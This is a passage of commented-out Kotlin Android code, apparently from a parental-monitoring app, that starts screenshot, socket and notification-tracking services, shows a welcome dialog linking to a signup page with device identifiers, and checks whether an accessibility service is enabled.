//                bindService(intent, socketServiceConnection, BIND_AUTO_CREATE)
//            }
//            Intent(this, ScreenshotService::class.java).also { intent ->
//                startForegroundService(intent)
//                bindService(intent, screenshotServiceConnection, BIND_AUTO_CREATE)
//            }
//            Intent(this, NotificationTrackerService::class.java).also { intent ->
//                startService(intent)
//            }
//        } catch (e: Exception) {
//            Log.e(TAG, "Failed to start services: ${e.message}", e)
//            withContext(Dispatchers.Main) {
//                Toast.makeText(this@MainActivity, "Error starting services", Toast.LENGTH_LONG)
//                    .show()
//            }
//        }
//    }
//
//    @Composable
//    fun WelcomeDialog() {
//        val context = LocalContext.current
//        var showDialog by remember { mutableStateOf(shouldShowDialog(context)) }
//        val uriHandler = LocalUriHandler.current
//val url = "https://parenly.techyza.com/signup?deviceId=$deviceId&deviceName=$deviceName"
//        if (showDialog) {
//            Dialog(
//                onDismissRequest = { /* Prevent dismissing by clicking outside */ }
//            ) {
//                Card(
//                    modifier = Modifier
//                        .fillMaxWidth()
//                        .padding(16.dp),
//                    colors = CardDefaults.cardColors(
//                        containerColor = MaterialTheme.colorScheme.surface
//                    )
//                ) {
//                    Column(
//                        modifier = Modifier
//                            .padding(16.dp),
//                        horizontalAlignment = Alignment.CenterHorizontally
//                    ) {
//                        Text(
//                            text = buildAnnotatedString {
//                                withStyle(
//                                    style = SpanStyle(
//                                        color = MaterialTheme.colorScheme.primary,
//                                        textDecoration = TextDecoration.Underline
//                                    )
//                                ) {
//                                    append("Click Here")
//                                }
//                            },
//                            modifier = Modifier.clickable { uriHandler.openUri(url) }
//                        )
//                        Spacer(modifier = Modifier.height(16.dp))
//                        Button(
//                            onClick = {
//                                showDialog = false
//                                saveDialogShown(context)
//                            }
//                        ) {
//                            Text("Dismiss")
//                        }
//                    }
//                }
//            }
//        }
//    }
//}
//
//
//fun isAccessibilityServiceEnabled(context: Context, service: Class<out android.accessibilityservice.AccessibilityService>): Boolean {
//    return try {
//        val accessibilityManager = context.getSystemService(Context.ACCESSIBILITY_SERVICE) as android.view.accessibility.AccessibilityManager
//        accessibilityManager.getEnabledAccessibilityServiceList(android.accessibilityservice.AccessibilityServiceInfo.FEEDBACK_ALL_MASK)
//            .any { it.resolveInfo.serviceInfo.name == service.name }
//    } catch (e: Exception) {
//        Log.e("MainActivity", "Error checking accessibility: ${e.message}", e)
//        false
//    }
//}




